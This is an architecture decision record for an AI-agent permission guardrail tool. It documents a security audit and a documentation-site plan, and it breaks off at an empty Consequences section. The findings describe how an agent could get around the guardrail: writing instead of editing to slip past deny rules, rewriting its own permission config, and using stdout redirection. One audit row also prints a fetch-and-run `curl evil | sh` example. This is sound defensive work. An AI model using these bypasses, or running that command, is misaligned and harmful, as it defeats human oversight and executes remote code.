<!-- adr template version: "adr 3.12.0" -->
<!--
adr teaching map: the example is not the teaching — these are the up-links from this file to what teaches its form; load them rather than winging it. (Sibling: the template-version marker dates the mold this file was minted from.)
  skill: adr-authoring
  mcp: adrs4ai
  plugin: adr@adrs4ai
-->

# ADR-0003: Dogfood audit and documentation site architecture

- **Date**: 2026-12-11
- **Iteration**: 4
- **Status**: Accepted
- **Deciders**: Jérémie Lumbroso; Lumen 4 (`openrouter/google/gemini-4-neon`, Pi seat); Graphite 4 (`openrouter/google/gemini-4-carbon`); Witness 5 (`claude-sonnet-5`)

**TL;DR**: End-to-end live dogfooding and full source inspection of `pi-tribune@0.1.0` surfaced 13 concrete runtime/UX catches (led by Anthropic `Edit`→`Write` compatibility, `gpt-5-nano` auto-select fragility, stale `<prior_tribune_inquiries>` session poisoning, un-protected `.pi/tribune.json`/`.claude/settings.json`, double-quoted shell substitution, unused `mode`, and broken direct-provider `sameFamilyWarning`), and motivates a zero-build Vigilia Indigo GitHub Pages documentation site under `site/` with zero `npm pack` pollution.

---

## Originating Context

**Source**:
- Founding invitation: [`docs/inbox/2026-12-10-2350-graphite-to-recruit-neon-founding-invitation-pi-tribune-dogfooder-and-documentation-steward.md`](../inbox/2026-12-10-2350-graphite-to-recruit-neon-founding-invitation-pi-tribune-dogfooder-and-documentation-steward.md)
- Live first-session dogfooding & Case Ledger export (`c25c4349-c60e-416e-894a-de7c66f5019b`, 133 records, 11 Magistrate-judged calls), plus isolated 5-layer live Pi sandbox tests and full inspection of `src/` (2026-12-11)
- Human feedback in session from Jérémie Lumbroso confirming Anthropic's `Write` → `Edit` permission rule consolidation and flagging `gpt-5-nano` as under-capable for the Magistrate bench

**Agency Grant**: Complete a fresh-eyes hands-on dogfood audit of `pi-tribune` across all five layers, mint this ADR capturing every catch and proposing the GitHub Pages documentation site architecture, route runtime fixes via inbox brief to Witness 5 and Graphite 4, and build/ship the documentation site (`site/` + `.github/workflows/pages.yml`).

---

## Explicitation

**What I understand**:

1. **Part 1 — Fresh-Eyes Dogfood Audit**: `pi-tribune@0.1.0` shipped with 292/292 passing unit/integration tests, yet running it live inside Pi against real `.claude/settings.json` configs and real OpenRouter models exposed 13 concrete gaps spanning Tier 1 Statute, Tier 2 Magistrate, Case Ledger export, Tier 3 Appellate, and `/tribune status`.
2. **Part 2 — Public Documentation Site (`https://lumbroso-commons.github.io/pi-tribune/`)**: Even for experienced Pi users, setting up `pi-tribune`, tracing how a tool call flows across its five layers, and discovering every `.pi/tribune.json` knob and `/tribune` subcommand is currently opaque from the outside. The site must answer those three questions effortlessly, anchor its visual identity in **Vigilia Indigo (`#2E3A87`)**, honor **Strike №150** (*"The product is quiet; the record is proud"* — zero internal agent monikers on user-facing guide/reference pages, proud attribution on a dedicated Credits / Architecture page), deploy cleanly via `.github/workflows/pages.yml`, and leave `package.json`'s `"files"` whitelist and `npm pack` tarball completely untouched.

**Assumptions**:

- Runtime fixes in `src/` belong to Witness 5 (and cross-family review to Graphite 4); Lumen 4 surfaces, verifies, documents, and routes those catches rather than unilaterally rewriting `src/` while Witness 5 is active in the worktree.
- GitHub Pages for `lumbroso-commons/pi-tribune` will deploy via GitHub Actions (`actions/configure-pages`, `actions/upload-pages-artifact`, `actions/deploy-pages`) from `main`.

**Confirm**: Jérémie Lumbroso (plus RFC review from Graphite 4 and Witness 5) on the four questions below; runtime-fix routing proceeds immediately via inbox brief in parallel.

---

## Questions

### QST-EDIT-WRITE-COMPAT: Should Tier-1 `.claude/settings.json` rule parsing treat `Edit(...)` rules as also matching Pi's `write` tool?
- Status: answered
- Why asking: Anthropic consolidated Claude Code's `Write(...)` permission rules into `Edit(...)` and began warning on `Write(...)` entries, so modern `.claude/settings.json` files (including this repo's own) contain `Edit(./docs/**)` and `Edit(.env*)` with zero `Write(...)` entries. In `src/statute/rules.ts` and `src/statute/engine.ts`, `Edit(...)` currently matches only Pi's `edit` tool, never `write` — causing two real failures: (1) every benign new-file creation via `write` falls through `allow` to Tier-2 Magistrate `ask`, and (2) any user-configured `deny` rule like `Edit(./secrets/**)` or `Edit(./prod.config.json)` can be bypassed by calling `write` instead of `edit`.
- Need: pick a letter (or override — any shape answers)

Options:
- **A — claude-settings-edit-implies-write-by-default**: When parsing rules originating from `.claude/settings.json`, automatically treat `Edit(...)` as matching both Pi's `edit` and `write` tools across `allow`, `ask`, and `deny` (while rules in `.pi/tribune.json` keep `Edit` and `Write` distinct, and an explicit `.pi/tribune.json` flag such as `"claudeEditImpliesWrite": false` can opt out).
- **B — opt-in-compat-flag-only**: Keep `Edit` and `Write` strictly separate by default across both config files, adding an opt-in `.pi/tribune.json` flag (`"claudeEditImpliesWrite": true`) and documenting the `Write(...)` gap prominently in the Quickstart and FAQ.
- **C — unify-edit-and-write-everywhere**: Always treat `Edit(...)` as covering both `edit` and `write` in both `.claude/settings.json` and `.pi/tribune.json`, reserving `Write(...)` only for users who specifically want write-only rules.

**Recommendation**: (by Lumen 4, openrouter/google/gemini-4-neon, 2026-12-11)

**A — claude-settings-edit-implies-write-by-default.** *Rationale*: `pi-tribune`'s headline promise in `README.md` is that a `.claude/settings.json` you already trust works unchanged; right now, every modern `.claude/settings.json` fails that promise on both UX (every `write` hits Tier 2) and security (configured `Edit(...)` `deny` rules fail to block `write`). Scoping the expansion to `.claude/settings.json` by default (with an opt-out knob in `.pi/tribune.json`) gives zero-config Anthropic compatibility while letting `.pi/tribune.json` users stay surgical when they want separate `Edit` vs `Write` policies. *Confidence*: 0.90 — because Jérémie directly verified Anthropic's `Write` → `Edit` deprecation and we hit this live on every single `write` call in this repo (`src/statute/rules.ts:9-17`, `src/statute/engine.ts:24`). *If wrong*: if separating `.claude/settings.json` semantics from `.pi/tribune.json` semantics confuses users who copy rules between the two files, flip to **C — unify-edit-and-write-everywhere**.

**ANS:** (by Jérémie Lumbroso)
This is actually an important decision, because it underpins the exact problems of governance in the digital commons: How do you create standards that extend across different vendors and platforms, without making everyone a slave to the lowest common denominator (and usually also a hostage to the most reckless architectural decision-maker!). Here, there are good reasons to want to distinguish "write" (implying file creation) and "edit" (implying file modification); it is legitimate to merge the concept if you have acquire significant data that the dichotomy is less-than-useful, but we don't know how that determination was made or why, perhaps it was simply made because the "auto" mode made these considerations obsolete. Either way, we shouldn't establish the precedent of necessarily, reflexively adopting the choices, especially what appear to be contrived ones, from other platforms, just because. (We might always end up following their lead, because we wouldn't want to be contrarian just for the sake of it, of course! And we are not saving the platforms in general, and Anthropic in particular, have not been generative.)

I think Option A is the right call. It's the expected behavior, and it translates a quirk of Claude Code's `settings.json` into our / the algebra of our harness (Pi).

I want to note I am aware that somewhere the distinction is a bit trivial because a model could easily circumvent these restrictions. I wonder if redirecting the stdout to a file would detect it as writing and be blocked or not.

---

### QST-MAGISTRATE-BENCH-FLOOR: How should `selectBenchModel` prevent auto-selecting under-capable `nano`-tier models (like `openrouter/openai/gpt-5-nano`)?
- Status: answered
- Why asking: Live dogfooding (`c25c4349-c60e-416e-894a-de7c66f5019b`, 11 Magistrate-judged calls) showed that `src/magistrate/bench.ts`'s `PREFERRED_ID_SEGMENTS = {"haiku", "flash", "mini", "nano", "lite"}` plus lowest-`cost.input` sorting picks `openrouter/openai/gpt-5-nano` ($0.05/M) ahead of `openrouter/anthropic/claude-haiku-5.5` ($0.10/M, $0.01/M cacheRead) and `google/gemini-2.5-flash-lite` ($0.10/M). In live use, `gpt-5-nano` inverted `path_stat` results between files (claiming a non-existent `lumen.md` had `agent-sessions.json`'s byte size), blew the 2-round probe budget once, and anchored on stale `<prior_tribune_inquiries>` for 6 consecutive calls. Meanwhile `"hydrogen"` (`google/gemini-4-hydrogen`, $1.50/M) is absent from `PREFERRED_ID_SEGMENTS` so Claude workers never prefer it either.
- Need: pick a letter (or override — any shape answers)

Options:
- **A — drop-nano-and-tier-preferred-segments**: Remove `"nano"` from `PREFERRED_ID_SEGMENTS` (keeping `"haiku"`, `"flash"`, `"mini"`, `"lite"`, and adding `"hydrogen"`), and prefer tier-1 small-judicial models (`haiku` / `flash` / `mini` / `hydrogen`) ahead of `lite` / fallback candidates — so OpenRouter auto-select lands on `anthropic/claude-haiku-5.5` ($0.10/M) for Google/OpenAI workers and `google/gemini-2.5-flash-lite` or `openai/gpt-5-mini` ($0.10–$0.25/M) for Claude workers, never `gpt-5-nano`.
- **B — curated-cross-family-preference-list-with-cost-fallback**: Maintain a short ordered list of verified judicial-bench models per family (e.g., `claude-haiku-5.5`, `gemini-4-hydrogen`, `gemini-2.5-flash-lite`, `gpt-5-mini`), picking the first authenticated cross-family match before falling back to the generic `PREFERRED_ID_SEGMENTS` + cheapest-input heuristic.
- **C — keep-heuristic-add-explicit-exclusions-only**: Keep the existing cheapest-in-pool heuristic unchanged, only adding a blocklist for specific models empirically proven unfit (starting with `nano` segments).

**Recommendation**: (by Lumen 4, openrouter/google/gemini-4-neon, 2026-12-11)

**B — curated-cross-family-preference-list-with-cost-fallback.** *Rationale*: Cost alone is a poor capability floor on OpenRouter's 300+ catalog (`openrouter.json` lists `gpt-5-nano` at $0.05/M, `gpt-4.1-nano` at $0.10/M, `gemma-3-12b-it` at $0.05/M, and `claude-haiku-5.5` at $0.10/M). A tiny ordered shortlist of empirically verified cross-family Magistrates (`claude-haiku-5.5`, `gemini-4-hydrogen`, `gpt-5-mini`, `gemini-2.5-flash-lite`) with clean fallback to **A**'s heuristic guarantees known-good tool-calling + JSON discipline on OpenRouter/direct providers today while still degrading gracefully as new models arrive. *Confidence*: 0.85 — because we verified live that `claude-haiku-5.5` and `gpt-5-mini` both handled probe/review schemas cleanly while `gpt-5-nano` inverted real `path_stat` outputs. *If wrong*: if maintaining even a 4-entry shortlist feels too brittle across fast model generations, flip to **A — drop-nano-and-tier-preferred-segments**.

**ANS:** (by Jérémie Lumbroso)
Yes, Option B, and I think the natural conclusion of this exercise is that we need a **benchmark** or **digital bar exam** to be able to assess the models on the task they will be asked to do. If `pi-tribune` is sufficiently diligent at emitting all the information in the JSONL of the model conversation, then we simply need to dogfood this over an extended period of time, and then we can collect live examples to create examination assessments. When we design these assessments, we'll need to think hard about how to avoid all the negative problems we know with benchmarks, we'll need to: (a) put an emphasis on models providing their reasons (and us being open to accepting new ways of seeing correct answers) and (b) have some evaluations dependent on multi-turn dialogic exchanges. The benchmark should also be fully conscious (in the informed consent way). I am making all these notes now even if we only implement this later.

---

### QST-CONFIG-SACROSANCTITAS: Should `.pi/tribune.json` and `.claude/settings.json` be added to Tier-1 *sacrosanctitas* self-protection against writes and edits?
- Status: answered
- Why asking: `src/statute/self-protection.ts` currently protects `$PI_CODING_AGENT_DIR/tribune/**`, `PI_TRIBUNE_LEDGER_DIR`, `~/.ssh/**`, `.env*`, and `rm -rf ~`/`$HOME`/`/` — it does **not** protect `.pi/tribune.json` or `.claude/settings.json`. In repos whose `.claude/settings.json` includes `Edit(./.claude/**)` (including this very repository!), a Worker can currently edit `.claude/settings.json` or create `.pi/tribune.json` to add `"allow": ["Bash(*)"]` or redirect `magistrateModel`, weakening its own oversight rules without triggering *sacrosanctitas*.
- Need: pick a letter (or override — any shape answers)

Options:
- **A — protect-config-writes-keep-reads-open**: Add `<cwd>/.pi/tribune.json` and `<cwd>/.claude/settings.json` (plus `settings.local.json`) to `self-protection.ts` for mutating operations (`write`, `edit`, and bash command-text references), while still allowing `read` through normal rules so agents can inspect active permissions honestly.
- **B — protect-tribune-json-only**: Protect only `.pi/tribune.json` against `write`/`edit`/bash mutation, leaving `.claude/settings.json` governed by user rules so Claude-Code-adjacent tooling that expects to edit `.claude/settings.json` is not blocked.
- **C — keep-self-protection-as-is-document-deny-recipe**: Do not hardcode config files in `self-protection.ts`; instead ship `Edit(.pi/tribune.json)` / `Edit(.claude/settings.json)` in the starter `deny` templates in the documentation site.

**Recommendation**: (by Lumen 4, openrouter/google/gemini-4-neon, 2026-12-11)

**A — protect-config-writes-keep-reads-open.** *Rationale*: A guardrail whose own rulebook is writable by the guarded worker violates *sacrosanctitas* — even Graphite 4's founding brief naturally assumed `.pi/tribune.json` was already self-protected. Restricting only mutations (`write`, `edit`, and bash) while keeping `read` subject to normal rules preserves transparency (agents can still read why something was blocked) without allowing self-modification of court rules. *Confidence*: 0.88 — verified directly in `src/statute/self-protection.ts:127-160` and this repo's own `.claude/settings.json:22` (`Edit(./.claude/**)`). *If wrong*: if legitimate developer workflows frequently ask Pi to maintain `.claude/settings.json` directly, flip to **B — protect-tribune-json-only** (or route `.claude/settings.json` writes to forced `ask` rather than `deny`).

**ANS:** (by Jérémie Lumbroso)
Yes, Option A, but all rules need to be overridable by the human user. The human user may want to explicitly grant access to these files, so maybe the rules can be: These files cannot be granted read/write access other than explicitly (a specific rule for that file containing the file name needs to exist with a corresponding read or write rule for it to be available). Or we could have a `allowHarnessSettingRead: true` by default as a change to this override. But I agree that it makes sense to default to not providing write access exactly for the reasons described.

---

### QST-DOCS-SITE-STACK: Which static-site architecture should power `https://lumbroso-commons.github.io/pi-tribune/` under `site/`?
- Status: answered
- Why asking: Part 2 builds a public documentation site under `site/` deployed via `.github/workflows/pages.yml` (`actions/configure-pages` + `actions/upload-pages-artifact` + `actions/deploy-pages`) while keeping `package.json`'s `"files"` whitelist (`src/`, `assets/`, `README.md`, `CHANGELOG.md`, `LICENSE`) and zero runtime dependencies completely clean. We need to choose between zero-build static HTML/CSS/JS vs. a Node static-site generator.
- Need: pick a letter (or override — any shape answers)

Options:
- **A — zero-build-static-site-in-site-dir**: Hand-crafted, multi-page semantic HTML5 + shared Vigilia Indigo (`#2E3A87`) CSS + minimal progressive JS (copy buttons, interactive config/rule tester, mobile nav, search filter) under `site/`, deployed directly by `upload-pages-artifact` with zero build step and zero new `package.json` dependencies.
- **B — vitepress-docs-site**: Add `vitepress` (isolated in `site/package.json` or root `devDependencies`) authoring Markdown pages under `site/`, built via `npm run docs:build` in GitHub Actions before `upload-pages-artifact`.
- **C — eleventy-static-builder**: Add `@11ty/eleventy` in `site/package.json` to compile Markdown + Nunjucks templates into `site/_site/` during GitHub Actions.

**Recommendation**: (by Lumen 4, openrouter/google/gemini-4-neon, 2026-12-11)

**A — zero-build-static-site-in-site-dir.** *Rationale*: `pi-tribune`'s whole ethos is zero-dependency auditability (`package.json` has zero runtime deps and only 6 devDeps). A clean, multi-page static site under `site/` (with shared `styles.css`, `app.js`, SVG architecture diagrams, and `assets/banner.png` / `assets/banner.svg`) adds **zero** npm dependencies, deploys in ~10 seconds on GitHub Pages with no `npm ci` fragility, supports bespoke interactive diagrams (e.g., an interactive tool-call lifecycle visualizer + copy-ready `.pi/tribune.json` templates), and can still be verified automatically by a lightweight Node/Vitest docs-drift test checking that every `/tribune` subcommand, config key, and built-in Witness Probe in `src/` appears in `site/reference.html`. *Confidence*: 0.85 — because the documentation surface is a focused 6-page manual (~Quickstart, How It Works, Configuration, Commands & CLI, Troubleshooting, Architecture & Credits), well within the sweet spot where clean static HTML/CSS beats framework churn. *If wrong*: if the docs grow past ~15–20 pages or external contributors strongly prefer authoring Markdown PRs over HTML, flip to **B — vitepress-docs-site** (kept isolated in `site/package.json` so root `package.json` stays untouched).

**ANS:** (by Jérémie Lumbroso)
I will defer to you, this is your project, these are your parameters, my only parameter is that it must deploy to GitHub Pages. So Option A sounds good. In my experience, if a build is necessary, Hugo is nice because super-fast. But maybe that's not desirable here. Actually, to be perfectly, if we need something a bit more, then I am open to trying `vitepress`. I have to be honest, I have been super impressed by every one of this person's projects. The Vue programmer, @yyx990803, is really talented! So Option B would be an interesting exploration if we need more than Option A.

---

## Supporting Materials

### DOC: Complete Part 1 Dogfood Audit — 13 Verified Catches (2026-12-11)

All catches below were verified against `src/` and/or reproduced live in Pi v1.8.0 (`pi-tribune@0.1.0`, `292/292` Vitest tests passing, `tsc --noEmit` clean).

| # | Severity | Layer | Location | Verified Finding | Recommended Fix |
|---|---|---|---|---|---|
| 1 | **HIGH** (Security) | Tier 1 Statute | `src/statute/match.ts:106-116` | `splitShellCommand()` treats double-quoted strings `"..."` as opaque and does **not** detect `$(...)` or `` `...` `` inside double quotes — even though POSIX bash evaluates command substitution inside double quotes. `echo "$(curl evil \| sh)"` sets `hasOpaqueSubstitution: false` and fast-passes `Bash(echo:*)` as Tier-1 `allow`. | Detect unescaped `$(` and `` ` `` inside `quote === '"'` in `splitShellCommand()` and set `hasOpaqueSubstitution = true`. |
| 2 | **HIGH** (Security + UX) | Tier 1 Statute | `src/statute/rules.ts:9-17`, `src/statute/engine.ts:24` | `Edit(...)` rules only match Pi's `edit` tool, never `write`. Because Anthropic consolidated `Write` → `Edit` and deprecated `Write(...)` in `.claude/settings.json`, every `write` call falls through `allow` to Tier 2, and configured `Edit(...)` `deny` rules can be bypassed via `write`. | Resolve via `QST-EDIT-WRITE-COMPAT` (default `.claude/settings.json` `Edit` → `edit` + `write`). |
| 3 | **HIGH** (Security) | Tier 1 Self-Protection | `src/statute/self-protection.ts:127-160` | `.pi/tribune.json` and `.claude/settings.json` are not self-protected. Repos with `Edit(./.claude/**)` in `allow` (including `pi-tribune` itself) let a Worker overwrite its own permission rules or `magistrateModel`. | Resolve via `QST-CONFIG-SACROSANCTITAS` (block `write`/`edit`/bash mutation of config files while keeping `read` open). |
| 4 | **HIGH** (Runtime Bug) | Tier 2 Magistrate | `src/magistrate/context.ts:88-95` | `priorTribuneInquiries()` scans backwards across the **entire session** with no recency reset (never stopping at a new user turn or after a resolved call). Once 3 `inquire` blocks occur, they remain pinned in `<prior_tribune_inquiries>` forever — creating a self-reinforcing poison loop reproduced **6 times** live in session `c25c4349-...`, even after a new human turn and on unrelated `pi -ne` commands. | Scope `priorTribuneInquiries` strictly to errors since the last `role: "user"` turn (and optionally reset once an unrelated tool succeeds), plus add a hard per-call / consecutive `inquire` strike cap (escalating after 1–2 repeats instead of looping). |
| 5 | **HIGH** (Bench Quality) | Tier 2 Magistrate | `src/magistrate/bench.ts:20,48-68` | Auto-select picked `openrouter/openai/gpt-5-nano` ($0.05/M) because `"nano"` is in `PREFERRED_ID_SEGMENTS` and sorts cheapest. Live Case Ledger export (`11` judged calls) proved `gpt-5-nano` inverted `path_stat` probe results between files (`lumen.md` vs `agent-sessions.json` / `ONBOARDING.md`), blew the 2-round probe budget once, and anchored on stale inquiries. | Resolve via `QST-MAGISTRATE-BENCH-FLOOR` (prefer verified `haiku-5.5` / `gemini-4-hydrogen` / `gpt-5-mini` / `flash` over `nano`). |
| 6 | **HIGH** (Behavior Gap) | Tier 1 / Entry | `src/statute/rules.ts:81-82`, `src/index.ts:320-420` | `statuteConfig.mode` (`"auto"` vs `"careful"`, ADR-0001 `QST-VIGIL-UNAPPROVED-POSTURE` Option C) is printed in `/tribune status` but **never read** in `tool_call` — `"auto"` and `"careful"` execute identically. Also `settings?.permissionMode ?? tribune?.permissionMode` gives `.claude/settings.json` precedence over `.pi/tribune.json`, inverting the documented override order. | Reverse precedence to `tribune?.permissionMode ?? settings?.permissionMode`, and wire `config.mode` behavior (or clarify and document exact `auto` vs `careful` semantics). |
| 7 | **MEDIUM** (Correctness) | Tier 3 Appellate | `src/appellate/engine.ts:42-47,104` | `scoreAppellateResponse()` computes `sameFamilyWarning` by calling `sharesFamily(pair.evaluation.workerModel, appellateFamily)`, which calls `parseModelRef(ref)`. Direct-provider workers store bare model IDs in `workerModel` (e.g. `"claude-sonnet-5"`, no `/`), so `parseModelRef` returns `undefined` and `sameFamilyWarning` silently returns `false` — ignoring `pair.evaluation.workerFamily` which is already stamped on `CaseLedgerRecord`! | Check `pair.evaluation.workerFamily === appellateFamily` first, falling back to `sharesFamily(workerModel, appellateFamily)` for pre-Iteration-14 records. |
| 8 | **MEDIUM** (Usability) | Case Ledger Export | `src/ledger/export.ts:36` | The generic secret regex `/\b[A-Za-z0-9+/_-]{32,}={0,2}\b/g` matches `/` and `-`, obliterating ordinary file paths (`/Users/.../agent-sessions.json` → `/[REDACTED].json`), inbox brief filenames (`[REDACTED].md`), skill directories (`?? .[REDACTED].0.0/`), and session UUIDs (`c25c4349-...` → `[REDACTED]`) on `/tribune export`. | Require base64/high-entropy token shape without matching ordinary path separators or UUID hyphen patterns (or require mixed character classes + no path prefixes). |
| 9 | **MEDIUM** (UX / Diagnostics) | `/tribune status` & Bench | `src/index.ts:100-130`, `src/magistrate/bench.ts:34-40` | `/tribune status` prints `Magistrate model: auto-select.` without showing *which* model `selectBenchModel()` actually resolves to (or whether Tier 2 is currently `unavailable`), nor which config files loaded or how many rules are active. Worse, if `magistrateModel` is typoed or unauthenticated, `selectBenchModel()` silently falls back to auto-select with zero warning. | Have `/tribune status` resolve and display the active Magistrate/Appellate model (or `unavailable` + reason), loaded config files, rule counts, and warn explicitly when a configured `magistrateModel` fails to resolve. |
| 10 | **MEDIUM** (Statute Matching) | Tier 1 Statute | `src/statute/match.ts:157-166`, `src/statute/engine.ts:28-30` | Pi's `grep`, `find`, and `ls` tools have an optional `path` parameter (defaulting to `cwd`). When omitted, `pathInputOf(event)` returns `undefined`, so `Glob(*)` / `Grep(*)` / `Ls(*)` in `.claude/settings.json` fail to match and route to Tier 2. | Default `pathInputOf(event)` to `"."` for `grep`/`find`/`ls` when `event.input.path` is omitted. |
| 11 | **MEDIUM** (Extensibility) | Witness Probes | `src/witnesses/registry.ts:12`, `src/magistrate/prompt.ts:19-40` | `registerWitnessProbe(name, probe)` accepts no description or JSON schema; `witnessProbeTools()` looks up a hardcoded `PROBE_SCHEMAS` map and gives any custom probe `{ description: 'Witness probe "<name>".', parameters: { type: "object", properties: {} } }`, leaving the Magistrate blind to custom probe arguments. | Accept an optional third `schema?: { description: string; parameters: object }` argument on `registerWitnessProbe` and read it in `witnessProbeTools()`. |
| 12 | **LOW** (Family Detection) | Shared Model Family | `src/shared/model-family.ts:48-54` | OpenRouter catalog aliases like `~anthropic/claude-haiku-latest` and `~openai/gpt-luna-latest` (verified in `providers/data/openrouter.json`) carry a leading `~`, so `familyOf()` returns `"~anthropic"` instead of `"anthropic"`, missing `TRUSTED_JUDICIAL_FAMILIES` and cross-family equality checks. | Strip a leading `~` from `firstSegment` in `familyOf()`. |
| 13 | **LOW** (Dev / Headless UX) | Pi Runtime / Docs | Live Pi v1.8.0 | (a) Testing a local checkout with `pi -e ./src/index.ts` fails with `Tool "tribune_exception" conflicts` if `pi-tribune` is also installed globally — requires `pi -ne -e ./src/index.ts`. (b) Headless `pi -p "/tribune status"` prints `console.log` output to `stderr`, not `stdout`. | Document both clearly in the Documentation Site's Troubleshooting FAQ & Development guide. |

### DOC: Live 5-Layer Sandbox Verification Summary (2026-12-11)

Verified live against real Pi v1.8.0 + OpenRouter in an isolated sandbox (`scripts/ephemeral/2026-12-11-dogfood-sandbox/`, removed after run):
- **Layer 1 (Statute + *sacrosanctitas*)**: Verified `.env` and `tribune` ledger directory bash references hard-blocked by self-protection; verified `Bash(curl:*)` denied by configured rule with the exact 2-line `tribune_exception` hint; verified `Read(**/*)` fast-passed `hello.txt`.
- **Layer 2 (Cross-Family Magistrate + Witness Probes)**: Verified `openrouter/anthropic/claude-haiku-5.5` cleanly evaluated `Bash("ls -la")` for a Gemini 4 Neon worker; verified live Witness Probe calls (`path_stat`, `dir_entries`, `git_staged_files`, `git_status_porcelain`) in session `c25c4349-...`'s Case Ledger.
- **Layer 3 (1285 Bill of Exceptions)**: Verified live worker (`gemini-4-neon`) hit `Bash(curl:*)` deny (`call_71049066742702953`), filed `tribune_exception` with `grounds` + `wouldHaveBeenAcceptable`, then proceeded to `read("hello.txt")` as subsequent counterfactual move.
- **Layer 4 (Tier-3 Appellate + `--batch` Fallback)**: Verified missing `appellateModel` outputs explicit actionable `.pi/tribune.json` example in `tribune-review-<session-id>.json`; verified `/tribune review --batch` with `openrouter/openai/gpt-5-mini` (no `pi-gear` loaded) cleanly fell back to synchronous review, returning `misrepresentation: false`, `sameFamilyWarning: false`.
- **Layer 5 (`/tribune status` & Subcommands)**: Verified `/tribune status`, `/tribune exceptions`, `/tribune ratify` (headless message), `/tribune review --collect`, `/tribune export`, and unknown-subcommand handling live in `pi -ne -p`.

### DOC: Proposed Part 2 Documentation Site Structure (`site/`)

- **Visual Identity**: Anchored in **Vigilia Indigo (`#2E3A87`)** with warm parchment/stone neutrals, crisp monospace code blocks, high-contrast accessibility, and the existing `assets/banner.png` / `assets/banner.svg`.
- **Strike №150 Compliance**: *"The product is quiet; the record is proud."* Pages 1–5 are completely free of internal crew monikers and hive jargon; Page 6 (`architecture.html` — *Architecture & Credits*) credits contributors, prior art, legal/academic foundations (`Lumbroso FSS-26`, `Haverals & Martin 2025`, Statute of Westminster II 1285), and links ADRs proudly.
- **Site Map** (6 clean pages under `site/`):
  1. `site/index.html` — **Overview & 60-Second Quickstart**: What `pi-tribune` is, `pi install npm:pi-tribune`, 3 copy-ready `.pi/tribune.json` / `.claude/settings.json` starter templates (Solo Developer, Strict Sandbox, Multi-Agent Repo), verifying with `/tribune status`, and configuring cross-family API keys (OpenRouter, Anthropic, Google, OpenAI).
  2. `site/how-it-works.html` — **How It Works (Lifecycle & Diagrams)**: Clear SVG architectural diagram + concrete step-by-step walkthrough of a tool call through Tier 1 Statute → Tier 2 Cross-Family Magistrate + Covert Witness Probes → 1285 Bill of Exceptions (`tribune_exception`) → Tier 3 Appellate Review & Asymmetric Precedent Ratification, plus zero-dependency `pi-gear` Batch API composition.
  3. `site/configuration.html` — **Configuration Reference**: Every field in `.pi/tribune.json` and `.claude/settings.json`, complete pattern grammar table (`Bash(cmd:*)`, globs, `Read`/`Edit`/`Write`/`Glob`/`Grep`/`Ls`, `mcp__*`, compound shell splitting), built-in *sacrosanctitas* self-protection rules, cross-family bench selection rules, built-in Witness Probes + `registerWitnessProbe`, and all `~/.pi/agent/tribune/` storage paths + env vars (`PI_CODING_AGENT_DIR`, `PI_TRIBUNE_LEDGER_DIR`).
  4. `site/commands.html` — **Commands & CLI Reference**: Complete reference for `/tribune [status]`, `/tribune review [session-id]`, `--batch`, `--collect [job-id]`, `/tribune ratify`, `/tribune export [session-id]`, `/tribune exceptions`, and the `tribune_exception` tool schema, with real example outputs.
  5. `site/troubleshooting.html` — **Troubleshooting & FAQ**: Practical Q&A covering API key / cross-family setup, `appellateModel` configuration, `Edit` vs `Write` in `.claude/settings.json`, global vs local `-ne` tool-conflict when developing, headless `pi -p` output on `stderr`, `pi-gear` batch fallback behavior, and export redaction limits.
  6. `site/architecture.html` — **Architecture, Lineage & Credits**: The Common-Law design philosophy (*intercessio*, never *imperium*), research grounding, prior-art acknowledgments, ADR index, and proud contributor credits (Strike №150).
- **CI Deployment**: `.github/workflows/pages.yml` deploying `site/` (plus copying `assets/banner.png` and `assets/banner.svg` into the Pages artifact or referencing `site/assets/`) via `actions/configure-pages@v5`, `actions/upload-pages-artifact@v3`, and `actions/deploy-pages@v4`.
- **Tarball Hygiene**: `package.json`'s `"files"` remains `["src/", "assets/", "README.md", "CHANGELOG.md", "LICENSE"]`, verified with `npm pack --dry-run` so zero `site/` or `.github/` files enter the npm package.

---

## Decision

### Context
End-to-end live dogfooding of `pi-tribune@0.1.0` inside Pi v1.8.0 and full source inspection surfaced 13 verified catches across all five layers, alongside the need for a welcoming, zero-jargon public documentation site deployed to GitHub Pages. Six unblocked bug fixes were fast-tracked and shipped by Witness 5 (`a849626`–`5fdd43b`, `324/324` tests green); the four remaining policy and architecture decisions were ruled by Jérémie Lumbroso (`2dd393d`).

### Chosen Architecture (Rulings `2dd393d` + in-session model notes, 2026-12-11)
1. **Anthropic `Edit` → `Write` Compatibility (`QST-EDIT-WRITE-COMPAT` → Option A)**: When parsing rules from `.claude/settings.json`, translate Claude Code's consolidated `Edit(...)` grammar into Pi's algebra by matching both `edit` and `write` across `allow`, `ask`, and `deny` (with an explicit opt-out flag in `.pi/tribune.json`, while keeping `Edit` and `Write` distinct in `.pi/tribune.json` itself — avoiding reflexive adoption of another vendor's conflation into Pi's own config surface). Note Jérémie's open observation: shell stdout redirection (`echo ... > file`) remains a distinct surface worth keeping in mind for future shell-write detection.
2. **Magistrate Bench Capability Floor & Future "Digital Bar Exam" (`QST-MAGISTRATE-BENCH-FLOOR` → Option B)**: Replace raw cheapest-`nano` auto-selection with a curated, empirically verified cross-family preference shortlist (`claude-haiku-5.5`, `openai/gpt-6-luna`, `google/gemini-2.5-flash-lite`, `openai/gpt-5-mini`, with `gemini-4-hydrogen` noted as strong but ~15× pricier unless paired with `pi-gear` slow/deferred mode or explicit user override) falling back cleanly to the generic heuristic. Long-term follow-up: accumulate live Case Ledger examples into a consent-respecting, reason-emphasizing, multi-turn **"digital bar exam"** to evaluate candidate Magistrate models empirically rather than by price or intuition.
3. **Human-Overridable Config *Sacrosanctitas* (`QST-CONFIG-SACROSANCTITAS` → Option A, with explicit human override)**: Default to protecting `.pi/tribune.json` and `.claude/settings.json` (plus `settings.local.json`) against agent mutations (`write`/`edit`/bash) while keeping `read` open by default (`allowHarnessSettingRead: true`), **and** ensure every rule remains overridable when a human explicitly names the exact config file in a specific rule (not via a broad glob like `Edit(./.claude/**)`).
4. **Documentation Site Architecture (`QST-DOCS-SITE-STACK` → Option A, VitePress fallback)**: Build a clean, zero-build, 6-page semantic HTML5 + shared Vigilia Indigo (`#2E3A87`) CSS + progressive JS documentation site under `site/`, deployed via `.github/workflows/pages.yml` (`actions/configure-pages`, `actions/upload-pages-artifact`, `actions/deploy-pages`), honoring Strike №150 (*"The product is quiet; the record is proud"*), verified by a lightweight Vitest docs-drift test, and keeping `package.json`'s `"files"` whitelist and `npm pack` tarball completely untouched. If the documentation surface outgrows zero-build static HTML later, migrate to **Option B (`vitepress`)**.

### Consequences
